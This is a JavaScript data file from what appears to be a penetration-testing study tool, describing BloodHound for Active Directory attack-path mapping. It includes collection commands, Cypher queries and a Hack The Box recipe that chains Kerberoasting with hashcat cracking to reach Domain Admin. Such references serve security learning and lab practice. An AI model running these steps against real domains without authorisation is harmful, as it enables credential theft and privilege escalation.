// NullPath Tool — BloodHound (Tier 1 Depth Upgrade)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'bloodhound', name: 'BloodHound', category: ToolCategory.ACTIVE_DIRECTORY, tier: ToolTier.TIER_1,
  platforms: ['Linux', 'Windows'], website: 'https://bloodhound.readthedocs.io', github: 'https://github.com/BloodHoundAD/BloodHound',
  attackPhases: [AttackPhase.RECON, AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'Active Directory attack path visualization — find the shortest path to Domain Admin.',
    longDescription: 'BloodHound uses graph theory to reveal hidden and often unintended relationships within an Active Directory environment. It maps users, groups, computers, GPOs, ACLs, and sessions into a Neo4j graph database, then finds attack paths from any node to Domain Admin. Essential for any AD engagement.',
    keyCapabilities: [
      'Attack path discovery (shortest path to DA)', 'ACL abuse detection', 'Kerberoastable user identification',
      'AS-REPRoastable user identification', 'Session mapping (who is logged in where)', 'Group membership analysis',
      'GPO abuse detection', 'Custom Cypher queries',
    ],
  },
  installation: { methods: [
    { platform: 'Kali', command: 'sudo apt install bloodhound neo4j', notes: 'Start neo4j first: sudo neo4j start' },
    { platform: 'CE', command: 'curl -L https://ghst.ly/getbhce | docker compose -f - up', notes: 'BloodHound Community Edition (newer)' },
  ], verifyCommand: 'bloodhound --version', requiredPrivileges: 'None (needs valid AD credentials for collection)' },
  coreConcepts: [
    { name: 'Components', items: [
      { flag: 'SharpHound', name: 'Collector (Windows)', description: '.exe or .ps1 — runs on target Windows to collect AD data', difficulty: Difficulty.BEGINNER },
      { flag: 'bloodhound-python', name: 'Collector (Linux)', description: 'Python collector — runs from attack box with valid creds', difficulty: Difficulty.BEGINNER },
      { flag: 'Neo4j', name: 'Database', description: 'Graph database that stores and queries AD relationships', difficulty: Difficulty.BEGINNER },
      { flag: 'BloodHound GUI', name: 'Visualizer', description: 'Electron app that visualizes attack paths', difficulty: Difficulty.BEGINNER },
    ]},
    { name: 'Key Queries', items: [
      { flag: 'Shortest Path to DA', name: 'Find DA Path', description: 'Pre-built query: shortest path from any owned user to DA group', difficulty: Difficulty.BEGINNER },
      { flag: 'Kerberoastable', name: 'Kerberoast Targets', description: 'Find all users with SPNs (Kerberoastable)', difficulty: Difficulty.BEGINNER },
      { flag: 'AS-REP Roastable', name: 'AS-REP Targets', description: 'Users with "Do not require Kerberos preauthentication"', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'High Value Targets', name: 'HVT', description: 'Nodes marked as high-value (DA, EA, DC)', difficulty: Difficulty.BEGINNER },
    ]},
  ],
  beginnerUsage: [
    { title: 'Collect Data (Linux)', command: 'bloodhound-python -u user -p password -d domain.htb -ns 10.10.10.x -c all', explanation: 'Collect ALL data from Linux attack box. Generates .json files for import.', output: 'INFO: Found AD domain: domain.htb\nINFO: Connecting to LDAP server: dc01.domain.htb\nINFO: Found 1 domains\nINFO: Found 42 users\nINFO: Found 15 groups', nextStep: 'Import .json files into BloodHound GUI → Analyze attack paths.' },
    { title: 'Collect Data (Windows)', command: '.\\SharpHound.exe -c all --zipfilename bloodhound.zip', explanation: 'Run SharpHound on compromised Windows host. Collects everything.' },
    { title: 'Start and Import', command: 'sudo neo4j start\nbloodhound &\n# Then: Import → Upload Data → select .json files', explanation: 'Start Neo4j database, launch BloodHound GUI, import collected data.' },
  ],
  intermediateUsage: [
    { title: 'Find All Kerberoastable Users', command: 'MATCH (u:User {hasspn:true}) RETURN u.name, u.description', explanation: 'Custom Cypher query to find Kerberoastable users with their descriptions.' },
    { title: 'Find Shortest Path from Owned', command: 'Mark your owned user → Right-click → "Shortest Path from Here" → Domain Admins', explanation: 'BloodHound calculates the shortest attack chain from your current access to DA.' },
    { title: 'ACL Abuse Chain', command: 'MATCH p=shortestPath((u:User {owned:true})-[r*1..]->(g:Group {name:"DOMAIN ADMINS@DOMAIN.HTB"})) RETURN p', explanation: 'Find attack paths that abuse ACL permissions (GenericAll, WriteDacl, etc.).' },
  ],
  htbRecipes: [
    { name: 'BloodHound → Kerberoast → DA', frequency: HTBFrequency.COMMON, difficulty: Difficulty.INTERMEDIATE, commands: [
      { step: 1, command: 'bloodhound-python -u user -p pass -d domain.htb -ns 10.10.10.x -c all', description: 'Collect AD data' },
      { step: 2, command: 'Import into BloodHound → Find Kerberoastable users', description: 'Identify attack path' },
      { step: 3, command: 'GetUserSPNs.py domain/user:pass -dc-ip 10.10.10.x -request', description: 'Request TGS tickets' },
      { step: 4, command: 'hashcat -m 13100 tickets.txt rockyou.txt', description: 'Crack ticket offline' },
    ], seenIn: ['HTB Active', 'HTB Sauna', 'HTB Forest'] },
  ],
  commonMistakes: [
    { mistake: 'Not collecting ALL data', why: 'Incomplete collection misses ACL abuse paths and session data.', fix: 'Always use -c all for comprehensive collection.' },
    { mistake: 'Not marking owned users', why: 'BloodHound can\'t calculate paths from unknown starting points.', fix: 'Right-click users → Mark as Owned. Then run "Shortest Path from Owned Principals".' },
    { mistake: 'Forgetting to start Neo4j', why: 'BloodHound needs Neo4j running. It won\'t start without it.', fix: 'Always run: sudo neo4j start BEFORE launching BloodHound.' },
  ],
  seeAlso: { tools: ['crackmapexec', 'kerbrute', 'impacket-psexec', 'rubeus'], technologies: [], externalLinks: [{ name: 'BloodHound Docs', url: 'https://bloodhound.readthedocs.io' }] },
};
